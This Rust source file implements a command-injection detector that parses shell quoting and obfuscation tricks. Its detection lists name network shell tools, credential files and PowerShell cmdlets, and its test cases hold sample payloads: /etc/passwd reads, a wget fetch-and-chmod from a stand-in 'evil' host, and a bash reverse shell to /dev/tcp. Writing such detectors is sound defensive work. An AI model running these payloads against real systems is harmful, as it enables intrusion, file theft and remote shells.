//! OS command injection.
//!
//! Reads the value the way a shell would: finds the places where a new
//! command can start (after `;`, `|`, `&`, newline, inside backticks or
//! `$( )`), undoes the quoting tricks used to hide a command name, and checks
//! whether what follows really is a command.

use std::collections::HashSet;
use std::sync::LazyLock;

use super::util::{PhraseSet, excerpt, first_of, has, hit};
use crate::{Category, Hit, Kind, Severity, ValueDetector};

pub struct CommandInjection;

/// Commands whose names are not ordinary English words.
const STRONG: &[&str] = &[
    "whoami", "ifconfig", "ipconfig", "uname", "wget", "curl", "nc", "ncat", "netcat", "bash", "zsh",
    "ksh", "csh", "dash", "python", "python2", "python3", "perl", "ruby", "php", "node", "lua",
    "nslookup", "dig", "ping", "ping6", "telnet", "chmod", "chown", "chgrp", "cat", "tac", "ls",
    "pwd", "printenv", "ps", "netstat", "powershell", "pwsh", "cmd", "certutil", "bitsadmin", "tftp",
    "ftp", "scp", "ssh", "base64", "xxd", "awk", "gawk", "sed", "busybox", "nohup", "crontab",
    "useradd", "adduser", "usermod", "systemctl", "service", "rm", "cp", "mv", "mkdir", "rmdir",
    "tar", "gzip", "gunzip", "unzip", "grep", "egrep", "xargs", "tee", "dd", "df", "du", "lsb_release",
    "hostname", "traceroute", "tracert", "nmap", "socat", "openssl", "mkfifo", "mknod", "ln",
    "passwd", "su", "sudo", "killall", "pkill", "tasklist", "taskkill", "systeminfo", "wmic", "reg",
    "net", "net1", "schtasks", "rundll32", "regsvr32", "mshta", "cscript", "wscript", "msiexec",
    "gcc", "cc", "java", "javac", "expr", "printf", "id", "sh", "echo", "sleep", "env", "touch",
    "kill", "exec", "eval", "source", "export", "alias", "apt", "apt-get", "yum", "dnf", "pip",
    "npm", "git", "svn", "docker", "kubectl", "iptables", "arp", "route", "ip", "ss", "lsof",
    "whereis", "which", "locate", "stat", "vim", "nano", "od", "hexdump", "strings",
    "nl", "rev", "uniq", "wc", "diff", "zip", "bzip2", "xz", "7z", "rsync", "getent", "finger",
    "uptime", "dmesg", "mount", "umount", "lsblk", "fdisk", "chattr", "setfacl", "getfacl",
    "iwr", "iex", "irm", "iwmi", "gwmi", "regedit", "lastlog", "htop", "zcat", "bzcat", "xzcat", "zstdcat",
    "gunzip", "unxz", "bunzip2", "perl5", "php5", "php7", "php8", "pip3", "irb", "gdb", "g++", "clang",
];

/// Commands that are also common words. They count only with shell-looking
/// arguments, or glued to the separator.
const WEAK: &[&str] = &[
    "more", "less", "find", "head", "tail", "sort", "who", "type", "dir", "set", "cut", "file",
    "copy", "del", "move", "date", "time", "test", "top", "free", "host", "mail", "make", "watch",
];

/// Substrings that only appear when someone is driving a shell.
const SHELL_ONLY: &[&str] = &[
    "/bin/sh", "/bin/bash", "/bin/dash", "/bin/zsh", "/dev/tcp/", "/dev/udp/", "bash -i", "bash -c",
    "sh -c ", "sh -i", "cmd.exe", "cmd /c", "cmd /k", "powershell -", "powershell.exe", "nc -e",
    "nc -c", "ncat -e", "|sh", "| sh", "|bash", "| bash", "chmod +x", "chmod 777", "${ifs}", "$ifs",
    "downloadstring(", "invoke-expression", "iex(", "frombase64string(", "-encodedcommand",
    "mkfifo /tmp", "/etc/passwd", "/etc/shadow", "2>&1", ">/dev/null", "> /dev/null",
];

/// A much longer list of Unix and Windows command names (from the OWASP
/// CRS, see `data/crs/README.md`). Many are ordinary words, so they count
/// only where a command is clearly expected.
static KNOWN: LazyLock<HashSet<&'static str>> =
    LazyLock::new(|| include_str!("../../data/crs/commands.txt").lines().filter(|l| l.len() >= 2).collect());

/// Commands that run another command given as their argument.
const WRAPPERS: &[&str] = &[
    "time", "watch", "nohup", "nice", "ionice", "sudo", "doas", "env", "timeout", "exec", "command", "setsid",
    "stdbuf", "strace", "ltrace", "xargs", "busybox", "unbuffer", "chroot", "flock",
];

/// PowerShell cmdlets that fetch, run or change things.
const CMDLETS: &[&str] = &[
    "invoke-expression", "invoke-webrequest", "invoke-restmethod", "invoke-command", "invoke-item",
    "invoke-wmimethod", "invoke-cimmethod", "start-process", "stop-process", "remove-item", "get-content",
    "set-content", "add-content", "new-object", "get-childitem", "get-process", "get-wmiobject",
    "get-ciminstance", "start-bitstransfer", "set-executionpolicy", "import-module", "add-type", "out-file",
    "start-job", "new-item", "copy-item", "move-item", "get-credential", "get-itemproperty",
    "set-itemproperty", "new-service", "new-itemproperty", "start-service", "stop-service",
    "invoke-mimikatz", "invoke-shellcode", "get-clipboard", "set-mppreference", "add-mppreference",
];

static CMDLET_SET: LazyLock<PhraseSet> = LazyLock::new(|| PhraseSet::new(CMDLETS));

static SHELL_ONLY_SET: LazyLock<PhraseSet> = LazyLock::new(|| PhraseSet::new(SHELL_ONLY));

fn is_separator(b: u8) -> bool {
    matches!(b, b';' | b'|' | b'&' | b'\n' | b'\r' | b'`')
}

/// Read one shell word starting at `i`, with quoting and escapes removed.
/// Returns the cleaned word, the index after it, and whether the word was
/// obfuscated (quotes, backslashes or globs inside the name).
fn read_word(s: &[u8], mut i: usize) -> (Vec<u8>, usize, bool) {
    let mut word = Vec::new();
    let mut obfuscated = false;
    // A quote only hides a name when it sits inside it (`c'a't`), not when
    // it wraps the whole word (`"call"`, as in JSON).
    let mut quote_inside = false;
    while i < s.len() {
        let b = s[i];
        if quote_inside && (b.is_ascii_alphanumeric()) {
            obfuscated = true;
        }
        match b {
            // An empty `` pair expands to nothing: wh``oami.
            b'`' if s.get(i + 1) == Some(&b'`') && !word.is_empty() => {
                obfuscated = true;
                i += 1;
            }
            b'\'' | b'"' => quote_inside = !word.is_empty(),
            b'\\' => {
                obfuscated = true;
                if let Some(&n) = s.get(i + 1) {
                    if !n.is_ascii_whitespace() {
                        word.push(n.to_ascii_lowercase());
                    }
                    i += 1;
                }
            }
            b'$' => {
                let rest = &s[i + 1..];
                // `$IFS`, `${IFS}` and `$IFS$9` stand for whitespace.
                let upper: Vec<u8> = rest.iter().take(5).map(u8::to_ascii_uppercase).collect();
                if upper.starts_with(b"IFS") || upper.starts_with(b"{IFS}") {
                    break;
                }
                // `$@`, `$*`, `$1`, `$u` expand to nothing in a typical shell.
                match rest.first() {
                    Some(b'@' | b'*') => {
                        obfuscated = true;
                        i += 1;
                    }
                    Some(c) if c.is_ascii_digit() => {
                        obfuscated = true;
                        i += 1;
                    }
                    // An unset variable glued to the name: `sh$x -c id`.
                    Some(c) if c.is_ascii_alphabetic() && !word.is_empty() => {
                        let n = rest.iter().take_while(|c| c.is_ascii_alphanumeric() || **c == b'_').count();
                        match rest.get(n) {
                            None => {}
                            Some(c) if c.is_ascii_whitespace() || is_separator(*c) => {}
                            _ => break,
                        }
                        obfuscated = true;
                        i += n;
                    }
                    _ => break,
                }
            }
            b'?' | b'*' | b'[' | b']' => {
                obfuscated = true;
                word.push(b);
            }
            _ if b.is_ascii_whitespace() || is_separator(b) || matches!(b, b'(' | b')' | b'<' | b'>' | b'{' | b'}' | b',' | b'=' | b':') => break,
            _ => word.push(b.to_ascii_lowercase()),
        }
        i += 1;
    }
    (word, i, obfuscated)
}

fn glob_match(pattern: &[u8], text: &[u8]) -> bool {
    match (pattern.first(), text.first()) {
        (None, None) => true,
        (Some(b'*'), _) => glob_match(&pattern[1..], text) || (!text.is_empty() && glob_match(pattern, &text[1..])),
        (Some(b'?'), Some(_)) => glob_match(&pattern[1..], &text[1..]),
        (Some(p), Some(t)) if p == t => glob_match(&pattern[1..], &text[1..]),
        _ => false,
    }
}

enum Cmd {
    Strong(&'static str),
    Weak(&'static str),
    /// Only in the long list: trusted least.
    Known(&'static str),
}

/// Resolve a cleaned word to a known command, looking through directory
/// prefixes (`/usr/bin/id`) and glob patterns (`/???/c?t`).
fn lookup(word: &[u8]) -> Option<Cmd> {
    if word.is_empty() || word.len() > 40 {
        return None;
    }
    let base = word.rsplit(|&b| b == b'/').next().unwrap_or(word);
    let base = base.strip_suffix(b".exe").unwrap_or(base);
    let globbed = base.iter().any(|b| matches!(b, b'?' | b'*'));
    if globbed {
        // `/???/c?t`: trusted with a directory prefix, or when only `?` is
        // used and enough of the name is spelled out.
        let literal = base.iter().filter(|b| b.is_ascii_alphanumeric()).count();
        let only_question = !base.contains(&b'*');
        if !(word.contains(&b'/') && literal >= 1 || only_question && literal >= 2) {
            return None;
        }
        return STRONG.iter().find(|c| c.len() >= 2 && glob_match(base, c.as_bytes())).map(|c| Cmd::Strong(c));
    }
    if let Some(c) = STRONG.iter().find(|c| c.as_bytes() == base) {
        return Some(Cmd::Strong(c));
    }
    if let Some(c) = WEAK.iter().find(|c| c.as_bytes() == base) {
        return Some(Cmd::Weak(c));
    }
    std::str::from_utf8(base).ok().and_then(|b| KNOWN.get(b)).map(|c| Cmd::Known(c))
}

/// Whether `word` is a well-known command name.
pub(super) fn is_command(word: &[u8]) -> bool {
    matches!(lookup(word), Some(Cmd::Strong(_)))
}

fn skip_blank(s: &[u8], mut i: usize) -> usize {
    loop {
        while i < s.len() && (s[i] == b' ' || s[i] == b'\t') {
            i += 1;
        }
        let upper: Vec<u8> = s[i..].iter().take(6).map(u8::to_ascii_uppercase).collect();
        if upper.starts_with(b"${IFS}") {
            i += 6;
        } else if upper.starts_with(b"$IFS") {
            i += 4;
            if s.get(i) == Some(&b'$') && s.get(i + 1).is_some_and(u8::is_ascii_digit) {
                i += 2;
            }
        } else {
            return i;
        }
    }
}

/// What follows a command name.
struct Args {
    /// Nothing, or only another separator / closing delimiter.
    none: bool,
    /// Looks like shell arguments: a flag, a path, a variable, a redirect.
    shell_like: bool,
}

fn args_after(s: &[u8], end: usize) -> Args {
    let i = skip_blank(s, end);
    let Some(&b) = s.get(i) else { return Args { none: true, shell_like: false } };
    if is_separator(b) || matches!(b, b')' | b'}' | b'#') {
        return Args { none: true, shell_like: false };
    }
    // There must be a gap between the command and its argument.
    let gap = i > end || matches!(b, b'<' | b'>');
    let shell_like = gap
        && (matches!(b, b'-' | b'/' | b'~' | b'$' | b'<' | b'>' | b'.' | b'\'' | b'"' | b'*')
            || s[i..].starts_with(b"http")
            || s[i..].iter().take(60).any(|c| matches!(c, b'/' | b'>' | b'|')));
    Args { none: false, shell_like: gap && shell_like }
}

/// How much a separator on its own suggests a shell.
#[derive(Clone, Copy, PartialEq)]
enum Sep {
    /// `;`, `&&`, `||`, backtick, `$(`.
    Strong,
    /// A lone `|` or `&`, or a line break: common in ordinary text.
    Weak,
}

/// Whether a command starts at `sep_end`, just after a separator.
fn command_at(s: &[u8], sep_end: usize, sep: Sep, leading: bool) -> Option<String> {
    let i = skip_blank(s, sep_end);
    let glued = i == sep_end;
    let raw_start = i;
    let (word, end, obfuscated) = read_word(s, i);
    let cmd = lookup(&word)?;
    // Code and data, not a command: `printf(`, `"call":`, `id=5`, `base64,`.
    if matches!(s.get(end), Some(b'(' | b'{' | b',' | b'=' | b':' | b'.')) {
        return None;
    }
    // Unix command names are lowercase; `Java` on its own line is a word.
    let capitalised = s[raw_start..end].iter().any(u8::is_ascii_uppercase);
    let mut args = args_after(s, end);
    // Two-letter names (`nc`, `id`) need real whitespace before an argument:
    // `|nc>o` in random data is not a redirect.
    if word.len() <= 2 && skip_blank(s, end) == end {
        args.shell_like = false;
    }
    let plain_args = !args.none && !args.shell_like;
    if let Cmd::Known(name) = cmd {
        // The long list: only with shell-looking arguments after a real
        // separator, or when the value opens with the separator.
        let ok = !capitalised && word.len() >= 3 && sep == Sep::Strong && (args.shell_like || leading && glued && (args.none || obfuscated));
        return ok.then(|| name.to_string());
    }
    let ok = match (cmd_strength(&cmd), sep) {
        _ if capitalised => args.shell_like,
        (true, Sep::Strong) => args.none || args.shell_like || obfuscated || (plain_args && word.len() >= 4),
        (true, Sep::Weak) => args.shell_like || obfuscated || (args.none && (glued || word.len() >= 5)) || (glued && plain_args && word.len() >= 5),
        (false, Sep::Strong) => args.shell_like || (glued && args.none && word.len() >= 3),
        (false, Sep::Weak) => args.shell_like && glued,
    };
    let (Cmd::Strong(name) | Cmd::Weak(name) | Cmd::Known(name)) = cmd;
    ok.then(|| name.to_string())
}

fn cmd_strength(c: &Cmd) -> bool {
    matches!(c, Cmd::Strong(_))
}

/// Text a shell could be given: no control bytes beyond tab and line breaks.
fn is_texty(s: &[u8]) -> bool {
    !s.iter().any(|&b| b < 0x20 && !matches!(b, b'\t' | b'\n' | b'\r') || b == 0x7f) && std::str::from_utf8(s).is_ok()
}

impl ValueDetector for CommandInjection {
    fn name(&self) -> &'static str {
        "cmdi"
    }

    fn applies(&self, kind: Kind) -> bool {
        kind.is_parameter() || kind.is_name() || matches!(kind, Kind::Header | Kind::Path | Kind::Filename)
    }

    fn detect(&self, bytes: &[u8], kind: Kind) -> Option<Hit> {
        if let Some(h) = self.detect_shell(bytes, kind) {
            return Some(h);
        }
        // `|getent+hosts+x.example.&`: `+` standing for the spaces, in a
        // value that was not form-decoded.
        if bytes.len() <= 2048 && !bytes.contains(&b' ') && bytes.iter().filter(|b| **b == b'+').count() >= 1 && bytes.iter().any(|b| is_separator(*b)) {
            let spaced: Vec<u8> = bytes.iter().map(|b| if *b == b'+' { b' ' } else { *b }).collect();
            return self.detect_shell(&spaced, kind);
        }
        None
    }
}

impl CommandInjection {
    fn detect_shell(&self, bytes: &[u8], kind: Kind) -> Option<Hit> {
        if bytes.len() < 2 {
            return None;
        }
        let cat = Category::CommandInjection;
        let lower = bytes.to_ascii_lowercase();
        let s = bytes;

        // Shellshock: a function definition in a value.
        let t = lower.trim_ascii_start();
        if t.starts_with(b"() {") || t.starts_with(b"(){") {
            return hit(cat, Severity::Critical, "bash function definition (Shellshock)");
        }

        if !is_texty(s) {
            return None;
        }
        // Argument injection: the value becomes an option that makes the
        // program it is passed to run a command.
        if t.starts_with(b"-") {
            const OPTIONS: &[&str] = &[
                "--open-files-in-pager=", "--checkpoint-action=", "--use-compress-program", "-oproxycommand=", "--upload-pack=",
                "--receive-pack=", "--to-command=", "--pre-invoke=", "--post-invoke=", "--rsh=", "-e sh", "--exec=", "--ssh=", "-tvtt=",
                "--config=core.sshcommand", "-c core.sshcommand", "--output-document=", "-oproxycommand ",
            ];
            if let Some(o) = OPTIONS.iter().find(|o| t.starts_with(o.as_bytes())) {
                return hit(cat, Severity::Critical, format!("option `{}` that runs a command (argument injection)", o.trim_end_matches('=')));
            }
        }
        let full = kind.is_parameter() || kind.is_name() || matches!(kind, Kind::Filename | Kind::Path);
        // Many line breaks mean a document (code, GraphQL, prose), where a
        // line starting with a command name proves nothing.
        let line_breaks = s.iter().filter(|&&b| b == b'\n').count();

        // Command substitution: `...` and $(...).
        //
        // Backticks pair in order, as a shell reads them: in
        // "`a` which `b`" only `a` and `b` are substitutions, never the
        // words between a closing backtick and the next opening one.
        // An escaped backtick (\`) is not one, and the last one opened must
        // be closed.
        let ticks: Vec<usize> = (0..s.len()).filter(|&i| s[i] == b'`' && s[..i].iter().rev().take_while(|&&b| b == b'\\').count() % 2 == 0).collect();
        let opening = |i: usize| ticks.binary_search(&i).is_ok_and(|n| n % 2 == 0 && n + 1 < ticks.len());
        let mut i = 0;
        while i < s.len() {
            let open = match s[i] {
                b'`' => Some(i + 1),
                b'$' if s.get(i + 1) == Some(&b'(') && s.get(i + 2) != Some(&b'(') => Some(i + 2),
                b'<' | b'>' if s.get(i + 1) == Some(&b'(') && full => Some(i + 2),
                _ => None,
            };
            let closed = s[i] != b'`' || opening(i);
            if let Some(start) = open
                && closed
                && let Some(cmd) = command_at(s, start, Sep::Strong, false)
            {
                return hit(cat, Severity::Critical, format!("command substitution runs `{cmd}`: {}", excerpt(&s[i.saturating_sub(15)..])));
            }
            i += 1;
        }

        if !full {
            // Headers and the path: only unmistakable shell material.
            if let Some(m) = first_of(&lower, &["/bin/sh", "/bin/bash", "/dev/tcp/", "${ifs}", "$ifs"]) {
                return hit(cat, Severity::Critical, format!("shell syntax `{m}`"));
            }
            return None;
        }

        // A command after a separator.
        let mut i = 0;
        while i < s.len() {
            if is_separator(s[i]) && s[i] != b'`' {
                let mut j = i + 1;
                while j < s.len() && matches!(s[j], b'|' | b'&' | b';') {
                    j += 1;
                }
                let run = &s[i..j];
                let line_break = matches!(s[i], b'\n' | b'\r');
                // A value that begins with the separator has no other reading.
                let leading = s[..i].iter().all(u8::is_ascii_whitespace);
                let sep = if run.contains(&b';') || run.len() >= 2 && !line_break || leading { Sep::Strong } else { Sep::Weak };
                if line_break && line_breaks > 2 {
                    i = j;
                    continue;
                }
                if let Some(cmd) = command_at(s, j, sep, leading) {
                    // `en|id|ms` is a list of short codes, not a pipeline.
                    let code_list = s.split(|&b| b == b'|' || b == b'&').all(|p| p.len() <= 3 && p.iter().all(u8::is_ascii_alphabetic));
                    if !(sep == Sep::Weak && code_list) {
                        return hit(cat, Severity::Critical, format!("`{cmd}` after a shell separator: {}", excerpt(&s[i.saturating_sub(15)..])));
                    }
                }
                i = j;
            } else {
                i += 1;
            }
        }

        if let Some(m) = brace_expansion(s) {
            return hit(cat, Severity::Critical, format!("brace expansion builds `{m}`"));
        }
        if let Some(m) = bracket_glob(s) {
            return hit(cat, Severity::Critical, format!("glob pattern hides `{m}`"));
        }

        // PowerShell cmdlets.
        if let Some((at, name)) = CMDLET_SET.first_at(s)
            && !s[..at].last().is_some_and(|b| b.is_ascii_alphanumeric())
            && !s.get(at + name.len()).is_some_and(|b| b.is_ascii_alphanumeric() || *b == b'-')
        {
            // Opening the value, or right after a separator, it is being run;
            // further in it may only be mentioned.
            let before = s[..at].trim_ascii_end();
            let run = before.last().is_none_or(|b| is_separator(*b) || matches!(b, b'(' | b'{' | b'='));
            let sev = if run { Severity::Critical } else { Severity::High };
            return hit(cat, sev, format!("PowerShell cmdlet `{name}`"));
        }

        // The whole value is a command line.
        let mut start = skip_blank(s, 0);
        // `'time sh -c id`: a stray opening quote left over from the injection point.
        if matches!(s.get(start), Some(b'\'' | b'"')) && !s[start + 1..].contains(&s[start]) {
            start += 1;
        }
        let (mut word, mut end, mut obfuscated) = read_word(s, start);
        // `time sh -c id`, `watch -n 1 sh -i`: look through the wrapper.
        let mut wrapped = false;
        if WRAPPERS.iter().any(|w| w.as_bytes() == word) {
            let mut j = skip_blank(s, end);
            while j > end && s.get(j).is_some_and(|b| *b == b'-' || b.is_ascii_digit()) {
                let (_, e, _) = read_word(s, j);
                if e == j {
                    break;
                }
                end = e;
                j = skip_blank(s, e);
            }
            if j > end {
                let (w2, e2, o2) = read_word(s, j);
                if matches!(lookup(&w2), Some(Cmd::Strong(_))) {
                    (word, end, obfuscated, wrapped) = (w2, e2, o2, true);
                }
            }
        }
        let in_bin = word.starts_with(b"/") && (has(&word, "/bin/") || has(&word, "/sbin/"));
        let cmd = lookup(&word);
        if let Some(Cmd::Strong(name)) = cmd {
            let args = args_after(s, end);
            let signs = count_shell_signs(&lower);
            let exact = matches!(name, "whoami" | "ifconfig" | "ipconfig" | "systeminfo" | "printenv" | "tasklist") && args.none;
            // `\ls`, `wh$@oami`: nobody escapes a command name by accident.
            let escaped = obfuscated && !s[start..end].iter().any(|b| matches!(b, b'\'' | b'"')) && (args.none || args.shell_like);
            if exact || escaped || (args.shell_like && (signs >= 1 || obfuscated || wrapped || in_bin)) {
                return hit(cat, Severity::Critical, format!("value is a `{name}` command line"));
            }
            if args.shell_like && word.len() >= 2 && s.len() < 200 {
                return hit(cat, Severity::High, format!("value looks like a `{name}` command line"));
            }
        } else if let Some(Cmd::Known(name) | Cmd::Weak(name)) = cmd
            && in_bin
            && args_after(s, end).shell_like
        {
            return hit(cat, Severity::Critical, format!("value is a `{name}` command line"));
        }

        // `alias x=env&x whoami`
        if s[start..].to_ascii_lowercase().starts_with(b"alias ") {
            let rest = &s[start + 6..];
            let mut toks = rest.split(|b| b.is_ascii_whitespace()).filter(|t| !t.is_empty()).skip_while(|t| matches!(t[0], b'-' | b'+'));
            if toks.next().is_some_and(|t| t.len() >= 3 && t[0] != b'=' && t.contains(&b'=')) {
                return hit(cat, Severity::Critical, "shell alias definition");
            }
        }
        // cmd.exe: for %i in (set) do command
        if let Some(m) = batch_loop(&lower) {
            return hit(cat, Severity::Critical, format!("cmd.exe {m}"));
        }
        if let Some(i) = super::util::find(&lower, b"shell} -c ").or_else(|| super::util::find(&lower, b"$shell -c "))
            && (lower[..i + 1].ends_with(b"${s") || lower[i..].starts_with(b"$shell"))
        {
            return hit(cat, Severity::Critical, "runs $SHELL -c");
        }

        let signs = count_shell_signs(&lower);
        if signs >= 2 {
            return hit(cat, Severity::Critical, format!("shell syntax in value: {}", excerpt(bytes)));
        }
        if signs == 1 && (has(&lower, "${ifs}") || has(&lower, "$ifs") || has(&lower, "/dev/tcp/")) {
            return hit(cat, Severity::Critical, "shell-only syntax in value");
        }
        None
    }
}

/// `{cat,/etc/passwd}`, `{l,-lh}s`, `c{a,oun}t`, `{,ip,a}`, `{id,}`.
fn brace_expansion(s: &[u8]) -> Option<String> {
    let mut from = 0;
    while let Some(o) = s[from..].iter().position(|&b| b == b'{').map(|p| p + from) {
        from = o + 1;
        let Some(c) = s[o..].iter().take(60).position(|&b| b == b'}').map(|p| p + o) else { continue };
        let inner = &s[o + 1..c];
        if !inner.contains(&b',') || !inner.iter().all(|b| b.is_ascii_alphanumeric() || matches!(b, b',' | b'/' | b'.' | b'-' | b'_')) {
            continue;
        }
        let items: Vec<&[u8]> = inner.split(|&b| b == b',').collect();
        let word_byte = |b: &u8| b.is_ascii_alphanumeric() || matches!(b, b'/' | b'_' | b'-');
        let pre_len = s[..o].iter().rev().take_while(|b| word_byte(b)).count();
        let pre = &s[o - pre_len..o];
        let post_len = s[c + 1..].iter().take_while(|b| word_byte(b)).count();
        let post = &s[c + 1..c + 1 + post_len];
        let strong = |w: &[u8]| matches!(lookup(&w.to_ascii_lowercase()), Some(Cmd::Strong(_)));
        if !pre.is_empty() || !post.is_empty() {
            // The pieces around the braces complete a name: c{a,oun}t.
            for it in &items {
                let w = [pre, it, post].concat();
                if w.len() >= 2 && strong(&w) && !strong(pre) {
                    return Some(String::from_utf8_lossy(&w).into_owned());
                }
            }
            continue;
        }
        // The items are the command line: {cat,/etc/passwd}, {,ip,a}.
        let mut real = items.iter().filter(|i| !i.is_empty());
        let Some(first) = real.next() else { continue };
        let has_empty = items.iter().any(|i| i.is_empty());
        let argument = real.any(|i| matches!(i[0], b'-' | b'/' | b'.'));
        if strong(first) && (has_empty || argument) {
            return Some(String::from_utf8_lossy(first).into_owned());
        }
    }
    None
}

/// `/etc/pas[s]wd`, `/usr/bin/[u]name -a`: a one-character class spells a
/// letter without writing it.
fn bracket_glob(s: &[u8]) -> Option<String> {
    if !s.contains(&b'[') || !s.contains(&b'/') {
        return None;
    }
    for tok in s.split(|b| b.is_ascii_whitespace()) {
        if !tok.starts_with(b"/") || !tok.contains(&b'[') || tok.len() > 80 {
            continue;
        }
        let mut plain = Vec::with_capacity(tok.len());
        let mut i = 0;
        let mut classes = 0;
        while i < tok.len() {
            if tok[i] == b'[' {
                let neg = matches!(tok.get(i + 1), Some(b'!' | b'^'));
                let body = i + 1 + usize::from(neg);
                if tok.get(body + 1) == Some(&b']') && tok[body].is_ascii_alphanumeric() {
                    plain.push(if neg { b'?' } else { tok[body].to_ascii_lowercase() });
                    classes += 1;
                    i = body + 2;
                    continue;
                }
                return None;
            }
            plain.push(tok[i].to_ascii_lowercase());
            i += 1;
        }
        if classes == 0 {
            continue;
        }
        for target in ["/etc/passwd", "/etc/shadow", "/etc/hosts", "/etc/group", "/proc/self/environ"] {
            if glob_match(&plain, target.as_bytes()) {
                return Some(target.to_string());
            }
        }
        if has(&plain, "/bin/")
            && let Some(Cmd::Strong(name)) = lookup(&plain)
        {
            return Some(name.to_string());
        }
    }
    None
}

/// `for %i in (...) do`, `for /f "opts" %%a in (...) do`.
fn batch_loop(lower: &[u8]) -> Option<&'static str> {
    let mut from = 0;
    while let Some(i) = super::util::find_word(&lower[from..], "for").map(|p| p + from) {
        from = i + 3;
        let rest = &lower[i + 3..];
        let Some(pct) = rest.iter().take(80).position(|&b| b == b'%') else { continue };
        if !rest[..pct].iter().all(|b| b.is_ascii_whitespace() || b.is_ascii_alphanumeric() || matches!(b, b'/' | b'"' | b'=' | b',' | b'*' | b'-')) || pct == 0 {
            continue;
        }
        let after = &rest[pct..];
        if let Some(inn) = super::util::find(&after[..after.len().min(40)], b" in ")
            && after[inn + 4..].trim_ascii_start().starts_with(b"(")
            && super::util::find(&after[inn..after.len().min(inn + 300)], b") do ").is_some()
        {
            return Some("for loop");
        }
    }
    None
}

fn count_shell_signs(lower: &[u8]) -> usize {
    SHELL_ONLY_SET.distinct(lower)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn score(v: &str) -> u32 {
        CommandInjection.detect(v.as_bytes(), Kind::QueryValue).map_or(0, |h| h.severity.score())
    }

    #[test]
    fn attacks() {
        for v in [
            "127.0.0.1; cat /etc/passwd",
            "127.0.0.1|id",
            "127.0.0.1 && whoami",
            "a\nls -la",
            "`ping acs.nhz4e6ts.xaliyun.com`",
            "$(curl http://x/a.sh)",
            "x;c'a't /etc/passwd",
            "x;c\\at /etc/passwd",
            "x|/bin/c?t /etc/pass??",
            "x;cat${IFS}/etc/passwd",
            "x;cat$IFS$9/etc/passwd",
            "{cat,/etc/passwd}",
            "() { :;}; /bin/bash -c 'id'",
            "whoami",
            "wget http://evil/x.sh -O /tmp/x; chmod +x /tmp/x",
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "a & ping -n 3 127.0.0.1 &",
            "| powershell -enc aQBlAHgA",
            "a||sleep 5",
            "127.0.0.1 | whoami",
            "|getent hosts somehost.example.net.&",
            "| set /a 3482*7301",
            "; cat /et'c/pa'ss'wd",
            "127.0.0.1 && ls /etc",
            "127.0.0.1;wh``oami",
            "see `docs` and `id`",
            "\\`x\\` `id`",
            "1;sleep${IFS}5",
        ] {
            assert_eq!(score(v), 5, "{v}");
        }
    }

    #[test]
    fn benign() {
        for v in [
            "Tom & Jerry",
            // Markdown: the words between two quoted words are not inside one.
            "The frontend prefixes with `hostServer` which may be `/api`. Let me re-test `/api/rest/products`.",
            "use the no-colour flag (`-nc`; add `-j -o FILE` for JSONL output). Then `ffuf`.",
            "an escaped \\`id\\` is two backticks, not a substitution",
            "R&D department",
            "black & white; more to come",
            "News | Home",
            "a;b;c",
            "id=5;name=x",
            "cat",
            "ping me later",
            "the cat sat on the mat",
            "find more info here",
            "echo",
            "$(document).ready(function(){})",
            "$(this).find('a')",
            "price: $5 | $10",
            "x && y || z",
            "curl is a command line tool",
            "git push origin main",
            "please sleep well; date tbd",
            "{\n  user {\n    id\n    name\n  }\n  node {\n    id\n  }\n}",
            "int main()\r\n{\r\n    printf(\"hello\");\r\n}",
            "data:image/png;base64,iVBORw0KGgoAAAANSU",
            "Languages\nJava\nPython",
            "{\"a\":1,\r\"call\"\t:\rtrue}",
            "x`*xEc;L+{wG",
            "{a,b}",
            "1 | 2 | 3",
            "en|id|ms",
            "S|M|L",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
            "text/html; charset=utf-8",
            "a=1&echo=2",
            "Q&A; more below",
            "time & date",
        ] {
            assert_eq!(score(v), 0, "{v}");
        }
    }

    #[test]
    fn headers_only_flag_unmistakable_shell() {
        let h = |v: &str| CommandInjection.detect(v.as_bytes(), Kind::Header).map_or(0, |h| h.severity.score());
        assert_eq!(h("() { :; }; echo x"), 5);
        assert_eq!(h("x `id`"), 5);
        assert_eq!(h("Mozilla/5.0 (Windows NT 10.0; Win64; x64)"), 0);
        assert_eq!(h("a; cat b"), 0);
    }
}
